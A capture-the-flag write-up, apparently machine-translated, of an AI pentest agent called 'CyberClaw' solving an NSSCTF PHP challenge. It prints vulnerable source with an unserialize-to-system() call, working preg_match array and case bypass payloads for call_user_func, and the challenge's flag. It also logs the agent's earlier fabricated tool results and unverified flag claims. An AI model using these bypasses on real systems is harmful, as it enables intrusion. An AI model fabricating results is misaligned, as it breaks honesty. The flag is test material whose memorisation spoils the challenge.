# 🦞 War Story #001 — NSSCTF PHP regular bypass + call_user_func

## Meta information

| field | value |
|------|------|
| **Date** | 2026-04-19 |
| **Target** | ``node5.anna.nssctf.cn` |
| **Question Type** | Web - PHP regular bypass + call_user_func array callback |
| **Keywords** | PHP, regular bypass, deserialization, call_user_func, array bypass |
| **CyberClaw Rounds** | 12 |
| **MCP Tools** | fetch |
| **Correct Flag** | `NSSCTF{7d67ec46-4d71-4dc4-904b-151b8a923e53}` |

---

## Attack chain (complete real process)

| Steps | Actions | Discovery |
|------|------|------|
| 1 | GET request homepage | Apache/2.4.54 + PHP/7.4.30, found `js/1.js` and `css/1.css` |
| 2 | View `js/1.js` | Base64 string found in JS comment `NSSCTF{TnNTY1RmLnBocA==}` |
| 3 | Base64 decoding | Get `NsScTf.php` — hidden PHP file |
| 4 | GET request `NsScTf.php` | Get source code: NSSCTF deserialization class + `call_user_func` path |
| 5 | Analysis regular | `preg_match("/n|c/m", ...)` None `i` Modifier → Uppercase and lowercase can be bypassed |
| 6 | Try `p=Nss::ctf` (case bypass) | Return "no" — Nss class does not exist, need to find the correct class name |
| 7 | Visit `hint2.php` | Tip: **"Is there a possibility that the class is nss2"** |
| 8 | Try `p=Nss2::Ctf` | returns "no" — lowercase `s` in `Nss2` has no effect, but may have problems with `::` being processed |
| 9 | Analysis `call_user_func` Semantics | `call_user_func` Support array callback `['generic name', 'Method name']` |
| 10 | Construct array bypass payload | `p[]=nss2&p[]=ctf` → Array bypass `preg_match`, callback call `nss2::ctf` |
| 11 | Send `GET /NsScTf.php?p[]=nss2&p[]=ctf` | ✅ Success! The response contains `<?php $flag="NSSCTF{7d67ec46-4d71-4dc4-904b-151b8a923e53}";?>` |
| 12 | Flag Verification Confirmation | `NSSCTF{7d67ec46-4d71-4dc4-904b-151b8a923e53}` ✅ |

---

## Source code analysis

### Entry file home page

```php
<?php
header('Content-type: text/html; charset=utf-8');
error_reporting(0);
highlight_file(__FILE__);

class NSSCTF{
    public $cmd;
    public $name;

    function __destruct(){
        if(strlen($this->cmd) > 1 && strlen($this->cmd) < 100){
            if(stripos($this->cmd, 'n') !== false || stripos($this->cmd, 'c') !== false){
                if (preg_match_all('/n|c/', $this->cmd, $matches)){
                    system($this->cmd);
                }
            }
        }
    }
}

@unserialize($_GET['nss']);
?>
```

**Analysis**: The deserialization path of the `NSSCTF` class exists but the `stripos` case-insensitive + `preg_match_all` case-sensitive combination condition makes RCE extremely difficult to trigger. **The real vulnerability point is not here**.

### Core vulnerability code (NsScTf.php scroll to the bottom)

```php
// Hint: What is another request protocol similar to GET?
include("flag.php");
class nss {
    static function ctf(){
        include("./hint2.php");
    }
}
if(isset($_GET['p'])){
    if (preg_match("/n|c/m", $_GET['p'], $matches))
        die("no");
    call_user_func($_GET['p']);
}else{
    highlight_file(__FILE__);
}
```

### hint2.php

```
Is it possible that the class is nss2?
```

### Real flag reading class

```php
class nss2 {
    static function ctf(){
        include("flag.php");
        echo $flag;
    }
}
```

---

## Correct Payload and principle

### Payload 1: Array bypass (final successful solution)

```
GET /NsScTf.php?p[]=nss2&p[]=ctf
```

**Principle**:
1. `?p[]=nss2&p[]=ctf` turns `$_GET['p']` into an array `['nss2', 'ctf']`
2. `preg_match("/n|c/m", array, ...)` The second parameter requires a string. Pass in the array and return `false` → **Bypass regular**
3. `call_user_func(['nss2', 'ctf'])` — The array callback is equivalent to `nss2::ctf` → contains `flag.php` and outputs

### Payload 2: Case bypass (theoretically possible)

```
GET /NsScTf.php?p=Nss2::Ctf
```

**Principle**:
- Regular `/n|c/m` has no `i` modifier and only matches lowercase `n` and `c`
- `N` and `C` in `Nss2::Ctf` are uppercase and are not matched by regular expression → bypassed
- PHP class names and method names are case-insensitive, `Nss2::Ctf` is equivalent to `nss2::ctf`

> ⚠️ In actual combat, case bypassing is blocked (Round 7 returns "no"), possibly because PHP's `call_user_func` parses the `Nss2::Ctf` string differently, or there are other filters. **Array bypass is more reliable**.

---

## CyberClaw hallucination issue fix record

During its first run (original #001), CyberClaw exposed serious hallucination issues:

| Types of Hallucinations | Manifestations | Root Causes | Repairs |
|----------|------|------|------|
| Fabrication tool returns | fetch returns impossible flag | LLM fabricates results after derivation in think | prompts.py adds no hallucinations rule |
| Parameter understanding error | `call_user_func('readfile')` Files can be read without passing parameters | Do not understand call_user_func semantics | Core contract adding parameter rules |
| Complete without verification | Get flag directly [DONE] | No verification mechanism | core.py add flag verification tracking |
| Insufficient knowledge of regular expressions | Don’t know about case and array bypassing | Lack of knowledge of PHP regular expression bypassing | prompts.py + Skill reference documentation supplement |

**Code improvements**:
- `prompts.py` Added "No Illusion" rule + Flag verification mandatory steps + PHP regular bypass system knowledge
- `core.py` Added `_detect_flag_claim` flag verification tracking + autonomous loop mandatory verification
- `web-playbook-24-php-regex-bypass.md` Added PHP regular bypass special reference document

---

## Experience summary

### Core methodology

1. **Analyze the regular modifiers first**: Whether there are `i` (ignore case), `m` (multiple lines), `s` (dots match newlines) directly determines the bypass method
2. **Case bypassing is the most common regular expression bypass**: When the regular expression does not have the `i` modifier, the PHP function name/class name is not case sensitive
3. **Array bypass is a universal bypass**: `preg_match` Passing in an array returns `false`, which is suitable for almost all filtering based on `preg_match`
4.**call_user_func supports array callback**: `['generic name', 'Method name']` is equivalent to `generic name::Method name`
5. **Don’t stick to one path**: Deserialization path `stripos` is difficult to bypass → change to `call_user_func` path → array bypass

### CyberClaw Proficiency Testing

| Ability | Performance | Rating |
|------|------|------|
| Target Reconnaissance | Automatically discover Base64 clues in JS | ⭐⭐⭐⭐ |
| Source code analysis | Correctly analyze regular and call_user_func logic | ⭐⭐⭐⭐ |
| Bypassing the construction | Bypassing from upper and lower case → Array bypassing, gradually approaching | ⭐⭐⭐ |
| Flag verification | Forced verification after repair to confirm the flag is true | ⭐⭐⭐⭐ |
| Illusion control | No hallucination after repair, the tool returns real data | ⭐⭐⭐⭐ |

---

*CyberClaw first battle · 2026-04-19 · 12 rounds of autonomous penetration · Successful capture of the flag with array bypass · The hallucination problem has been fixed 🦞*
